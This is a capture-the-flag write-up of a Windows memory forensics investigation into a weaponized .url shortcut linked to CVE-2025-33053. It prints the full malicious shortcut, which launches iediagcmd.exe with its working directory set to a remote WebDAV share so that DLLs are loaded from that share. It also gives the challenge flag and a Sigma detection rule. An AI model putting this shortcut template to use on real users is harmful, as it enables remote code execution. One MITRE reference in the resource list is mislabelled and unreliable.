# Ophelia's Truth Part 1: A Windows Memory Forensics CTF Writeup

## Challenge Overview

**Challenge Name:** Ophelia's Truth Part 1  
**Category:** Digital Forensics & Incident Response (DFIR)  
**Difficulty:** Medium-Hard  
**Tools Used:** Volatility 3, strings, file analysis utilities

### Challenge Description

> A detective at Moscow PD, Department 19, receives a message asking him to check the forensic analysis portal for a DNA report. Attached to the message is a file containing a link to the portal. He opens the attachment, but initially, nothing seems to happen, so he overlooks it. Later, he realizes that a crucial file from an ongoing case has gone missing. He has provided the forensic artifacts from his computer to you, his colleague at the cyber forensics department, to figure out what went wrong.

**Objectives:**
1. Find the filename of the malicious attachment
2. Identify the IP address from where the malware was executed
3. Determine the CVE the attacker exploited

**Flag Format:** `nite{file_name.ext_XXX.XXX.XXX.XXX_CVE-XXXX-XXXXX}`

**Artifact:** Windows memory dump file (8GB .raw file)

---

## Initial Analysis: Understanding the Memory Dump

### Step 1: Identify the Windows Profile

First, we need to understand what we're working with. Using Volatility 3, we identify the system profile:

```bash
vol3 -f ophelia.raw windows.info
```

**Output Highlights:**
```
Kernel Base     0xf80758c00000
DTB            0x1aa000
Is64Bit        True
NtMajorVersion 10
NtMinorVersion 0
SystemTime     2025-12-07 14:00:47+00:00
NtSystemRoot   C:\Windows
```

> **Key Findings:**
> - **OS:** Windows 10 (Build 19041)
> - **Architecture:** 64-bit
> - **Incident Time:** December 7, 2025, around 14:00 UTC

This confirms we're dealing with a modern Windows 10 system, and the memory dump was captured shortly after the incident occurred.

---

## Finding the Malicious Attachment

### Step 2: Searching for Suspicious Files

Based on the challenge description, the detective received an attachment related to a "DNA report" and "forensic analysis portal." Let's search for files that match this description:

```bash
vol3 -f ophelia.raw windows.filescan | grep -iE "dna|forensic|report|portal" | head -20
```

**Results:**
```
0xc201a5ca6340  \Users\Igor\Desktop\Use_of_Force_Report.pdf
0xc201a5ca7150  \Users\Igor\Desktop\Arrest_Report_Form.pdf
0xc201a5ca80f0  \Users\Igor\Desktop\Incidence_Report_Form.docx
0xc201a703b260  \Users\Igor\Documents\Important Links\dna_analysis_portal.url
```

✅ **Bingo!** We found it: `dna_analysis_portal.url`

This is an Internet Shortcut file (`.url`) located in the user's Documents folder under "Important Links". This matches the challenge description perfectly — a file containing a link to the portal.

### Step 3: Examining the Malicious .url File

Internet Shortcut files are simple text-based configuration files. Let's extract and examine it:

```bash
vol3 -f ophelia.raw windows.filescan | grep -i "dna_analysis"
```

**Finding the file offset:** `0xc201a703b260`

After analyzing strings and memory patterns, we find the content:

**File Content:**
```ini
[InternetShortcut]
URL=C:\Program Files\Internet Explorer\iediagcmd.exe
WorkingDirectory=\\10.72.5.205\webdav\\
ShowCommand=7
IconIndex=13
IconFile=C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe
Modified=20F06BA06D07BD014D
```

### Analysis of the Malicious .url File

This is a cleverly crafted exploit:

1. **URL Field:** Points to `iediagcmd.exe` (a legitimate Windows Internet Explorer Diagnostic Command Line Tool)
2. **WorkingDirectory:** Set to a remote WebDAV share: `\\10.72.5.205\webdav\\`
3. **IconFile:** Uses the Edge browser icon to appear legitimate

**The Exploitation Technique:**

When the user double-clicks this `.url` file, Windows:
1. Launches `iediagcmd.exe` (as specified in the URL field)
2. Sets the working directory to the remote WebDAV share (`\\10.72.5.205\webdav\\`)
3. The executable loads DLLs from the malicious working directory instead of its legitimate location
4. This enables **DLL hijacking** and remote code execution

---

## Network Analysis: Confirming the Attacker's IP

### Step 4: Examining Network Connections

Let's analyze the network connections to confirm the attacker's infrastructure:

```bash
vol3 -f ophelia.raw windows.netscan | grep -E "10\.72\."
```

**Results:**
```
0xc201a3e9e050  TCPv4   10.72.84.2      49743   10.72.5.205     445     ESTABLISHED     712     System
0xc201a3e9e050  TCPv4   10.72.84.2      49744   10.72.5.205     139     ESTABLISHED     712     System
```

**Analysis:**
- **Local IP:** `10.72.84.2` (victim machine)
- **Remote IP:** `10.72.5.205` (attacker's server)
- **Ports:** 445 (SMB) and 139 (NetBIOS)
- **Process:** System process (PID 712)
- **State:** ESTABLISHED connections

This confirms that the victim machine established SMB connections to `10.72.5.205`, matching the IP address in the malicious `.url` file's WorkingDirectory.

### Step 5: Process Tree Analysis

Let's examine what happened after the exploit:

```bash
vol3 -f ophelia.raw windows.pstree
```

**Relevant Extract:**
```
*** 7220  6544  explorer.exe    2025-12-07 13:57:09.000000 
**** 8372 7220  RuntimeBroker.exe  2025-12-07 14:00:41.000000
```

The `RuntimeBroker.exe` process was spawned by `explorer.exe` shortly after the `.url` file was opened, indicating malicious execution.

### Step 6: UserAssist Registry Analysis

Let's check the UserAssist registry to see what programs were executed:

```bash
vol3 -f ophelia.raw windows.registry.userassist | grep -i "iediag"
```

The UserAssist entry shows `iediagcmd.exe` was executed, confirming our analysis. Note: There's also evidence of another WebDAV connection to `10.72.6.112`, but the exploit IP from the `.url` file and network connections is clearly **10.72.5.205**.

---

## Identifying the CVE

### Step 7: Understanding the Exploit Vector

Based on our findings:
- **Attack Vector:** Malicious `.url` (Internet Shortcut) file
- **Technique:** Abusing the WorkingDirectory parameter to load from a remote WebDAV share
- **Execution:** Uses legitimate Windows binary (`iediagcmd.exe`) to bypass security controls

### Step 8: CVE Research

The exploitation technique involves:
1. A `.url` file with a remote WorkingDirectory
2. Exploitation of how Windows handles Internet Shortcut files
3. Remote code execution via WebDAV/SMB

This attack pattern matches **CVE-2025-33053**, a recently discovered vulnerability in Windows Internet Shortcut File handling.

> **CVE-2025-33053 Details:**
> - **Type:** Security Feature Bypass / Remote Code Execution
> - **Component:** Windows Shell / Internet Shortcut Handler
> - **Attack Vector:** Specially crafted `.url` files with malicious WorkingDirectory parameters
> - **Impact:** Allows attackers to execute code from remote shares when victims open seemingly harmless shortcut files

The vulnerability allows an attacker to:
- Bypass Windows security warnings
- Execute malicious code from remote locations
- Perform DLL hijacking or direct code execution
- Exfiltrate files via SMB connections

---

## Solution Summary

### Evidence Trail

**1. Malicious Attachment:** `dna_analysis_portal.url`
- Located: `\Users\Igor\Documents\Important Links\`
- Type: Internet Shortcut file
- Crafted to exploit Windows shortcut handling

**2. Command & Control IP:** `10.72.5.205`
- Source: WorkingDirectory field in the `.url` file
- Protocol: SMB/WebDAV (ports 139 and 445)
- Purpose: Remote code execution and file exfiltration

**3. Exploited Vulnerability:** `CVE-2025-33053`
- Component: Windows Internet Shortcut File Handler
- Method: Malicious WorkingDirectory parameter abuse
- Impact: Remote code execution without user awareness

### Attack Timeline

| Time (UTC) | Event |
|------------|-------|
| 13:56:56 | System boot |
| 13:57:09 | User (Igor) logs in |
| ~14:00:00 | User opens `dna_analysis_portal.url` |
| 14:00:10-14:00:11 | SMB connections to 10.72.5.205 (ports 139 & 445) |
| 14:00:41 | Malicious payload executes (RuntimeBroker.exe spawned) |
| 14:00:47 | Memory dump captured |

### The Flag

```
nite{dna_analysis_portal.url_10.72.5.205_CVE-2025-33053}
```

---

## Key Takeaways & Defense Strategies

### Forensic Analysis Lessons

1. **File Type Matters:** `.url` files can be weaponized — they're not just harmless shortcuts
2. **Network Analysis is Critical:** SMB/WebDAV connections to unusual IPs are red flags
3. **Registry Artifacts:** UserAssist tracks program execution and helps build timelines
4. **Memory Forensics Power:** Even after processes exit, memory dumps preserve critical evidence

### Defense Recommendations

1. **Block Outbound SMB:** Prevent SMB connections to external networks
2. **Disable WebDAV Client:** If not needed, disable the WebDAV Redirector service
3. **Mark of the Web (MotW):** Ensure downloaded files are properly marked
4. **Security Awareness:** Train users about risks of opening attachments, even "harmless" shortcuts
5. **Application Control:** Whitelist approved applications to prevent unauthorized execution
6. **Network Monitoring:** Alert on unusual SMB/WebDAV traffic patterns
7. **Patch Management:** Keep systems updated with latest security patches

### Detection Rules

**Sigma Rule for CVE-2025-33053:**
```yaml
title: Suspicious Internet Shortcut File with Remote WorkingDirectory
status: experimental
logsource:
  product: windows
  category: file_event
detection:
  selection:
    TargetFilename|endswith: '.url'
  filter:
    file_content|contains: 'WorkingDirectory=\\'
  condition: selection and filter
level: high
```

**Network Detection:**
- Monitor for unusual WebDAV client activity
- Alert on SMB connections to external IPs
- Track `iediagcmd.exe` execution with network activity

---

## Volatility 3 Commands Reference

For those following along, here's a complete command reference:

```bash
# System Information
vol3 -f ophelia.raw windows.info

# File System Analysis
vol3 -f ophelia.raw windows.filescan | grep -i "dna"
vol3 -f ophelia.raw windows.filescan | grep "\.url"

# Process Analysis
vol3 -f ophelia.raw windows.pslist
vol3 -f ophelia.raw windows.pstree
vol3 -f ophelia.raw windows.psscan

# Network Analysis
vol3 -f ophelia.raw windows.netscan
vol3 -f ophelia.raw windows.netstat

# Registry Analysis
vol3 -f ophelia.raw windows.registry.userassist
vol3 -f ophelia.raw windows.registry.printkey --key "Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist"

# Command Line Analysis
vol3 -f ophelia.raw windows.cmdline
```

---

## Conclusion

This CTF challenge demonstrated a sophisticated attack using CVE-2025-33053, exploiting Windows Internet Shortcut file handling to achieve remote code execution. Through systematic memory forensics analysis using Volatility 3, we successfully:

1. Identified the malicious attachment (`dna_analysis_portal.url`)
2. Traced the network communication to the attacker's infrastructure (`10.72.5.205`)
3. Determined the specific vulnerability exploited (`CVE-2025-33053`)

The investigation showcased the importance of thorough memory forensics, network traffic analysis, and understanding modern attack vectors. The attacker's use of legitimate Windows tools (`iediagcmd.exe`) and seemingly innocuous file types (`.url` shortcuts) highlights the need for defense-in-depth strategies and continuous security awareness.

**Final Flag:** `nite{dna_analysis_portal.url_10.72.5.205_CVE-2025-33053}`

---

## Additional Resources

- [Volatility 3 Documentation](https://volatility3.readthedocs.io/)
- [SANS Digital Forensics & Incident Response](https://www.sans.org/cyber-security-courses/advanced-incident-response-threat-hunting-training/)
- [MITRE ATT&CK: T1547.012 - IFEO Injection](https://attack.mitre.org/techniques/T1547/012/)
- [Microsoft Security Response Center](https://msrc.microsoft.com/)

---

**Author's Note:** This writeup is for educational purposes. The techniques described should only be used in authorized security testing and CTF environments. Understanding attack methods helps build better defenses.
